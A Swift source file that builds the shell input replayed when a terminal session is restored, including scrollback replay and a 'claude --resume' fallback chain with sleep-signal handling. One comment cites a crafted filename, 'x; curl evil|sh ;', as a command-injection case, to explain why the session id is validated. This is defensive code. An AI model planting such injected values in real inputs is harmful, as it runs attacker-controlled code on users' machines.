import Foundation

/// Builds the shell input replayed into a terminal when a session is restored.
/// Pure and side-effect free so it can be unit-tested.
enum RestoreCommand {
    /// The test in the resume chain that says "the Claude before me was put to sleep" (exit 143,
    /// SIGTERM). fish has no `$?` — it rejects the whole line when it reads one, so nothing on it
    /// would run — and names the status `$status`. Every other shell the line can land in is POSIX
    /// enough for `$?`.
    static func endedBySleep(shell: String?) -> String {
        let name = shell.map { ($0 as NSString).lastPathComponent }
        return name == "fish" ? "test $status -eq 143" : "[ $? -eq 143 ]"
    }

    static func input(
        hasScrollback: Bool,
        scrollbackPath: String,
        startupCommand: String?,
        claudeSessionID: String?,
        resumeClaude: Bool,
        pendingInput: String? = nil,
        shell: String? = ProcessInfo.processInfo.environment["SHELL"]
    ) -> String? {
        var commands: [String] = []
        let willResumeClaude = resumeClaude && claudeSessionID != nil

        // Replay the saved scrollback (plain text) so the history is back.
        // `clear` wipes the injected command line, leaving just the history.
        // Skip it when we're resuming Claude: `claude --resume` redraws the
        // conversation itself, and the captured buffer would just be a snapshot
        // of its full-screen TUI.
        if hasScrollback && !willResumeClaude {
            let escaped = scrollbackPath.replacingOccurrences(of: "'", with: "'\\''")
            commands.append("clear; cat '\(escaped)' 2>/dev/null")
        }
        let hasStartup = !(startupCommand ?? "").isEmpty
        if let startup = startupCommand, hasStartup {
            commands.append(startup)
        }
        if willResumeClaude, let claudeID = claudeSessionID {
            // Resume THIS terminal's exact conversation; if that fails, fall back
            // to Claude's interactive session picker so the user can still choose
            // their conversation, and only then to a fresh session — so a Claude
            // session is essentially never lost. Never `claude --continue`: it
            // resumes the folder's most recent conversation, which may belong to
            // a different terminal.
            //
            // claudeID is interpolated into an executed shell line and its source
            // (a transcript filename, or a hook-recorded id) is not trusted. A
            // real session id is only letters, digits and hyphens; anything else
            // (a crafted `x; curl evil|sh ;` transcript name) drops to Claude's
            // interactive picker rather than running attacker-controlled text.
            let idIsSafe = !claudeID.isEmpty
                && claudeID.allSatisfy { $0.isLetter || $0.isNumber || $0 == "-" }
            // Exit 143 is SIGTERM — Planchette putting an idle Claude to sleep (`ClaudeSleep`):
            // the chain stops there instead of opening the picker and a fresh session, each of
            // which would hold the memory the sleep just freed.
            let asleep = endedBySleep(shell: shell)
            if idIsSafe {
                commands.append(
                    "claude --resume \(claudeID) || \(asleep) || claude --resume || \(asleep) || claude")
            } else {
                commands.append("claude --resume || \(asleep) || claude")
            }
        }

        var script = commands.isEmpty ? "" : commands.joined(separator: "\n") + "\n"
        // Best-effort: re-type unsent input at the prompt WITHOUT a newline, so
        // it sits there ready to edit and nothing runs. Only for a plain shell —
        // if we're launching Claude or a startup command, the input would land
        // in the wrong place.
        if !willResumeClaude, !hasStartup, let pending = pendingInput, !pending.isEmpty {
            script += pending
        }
        return script.isEmpty ? nil : script
    }
}
